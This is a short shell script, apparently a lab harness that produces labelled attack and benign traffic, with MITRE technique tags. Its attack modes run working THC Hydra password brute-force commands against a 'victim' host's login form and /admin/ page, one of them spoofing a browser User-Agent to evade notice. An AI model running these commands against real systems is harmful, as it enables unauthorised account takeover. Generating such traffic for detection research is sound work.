#!/bin/sh
# T1586.001 / T1110.001 brute force against a web application login with THC Hydra (real tool, lab target only).
sleep 2
case "$MODE" in
attack) hydra -l admin -P /lab/passwords.txt -t 4 -f -I victim http-post-form "/login:user=^USER^&pass=^PASS^:F=Login failed" ;;
attack-basic) hydra -l admin -P /lab/passwords.txt -t 4 -f -I victim http-get /admin/ ;;
attack-ua) hydra -l admin -P /lab/passwords.txt -t 4 -f -I victim http-post-form "/login:user=^USER^&pass=^PASS^:H=User-Agent\: Mozilla/5.0 Firefox/128.0:F=Login failed" ;;
benign) python3 /lab/human.py ;;
*) echo "unknown mode $MODE"; exit 2 ;;
esac
echo done $MODE
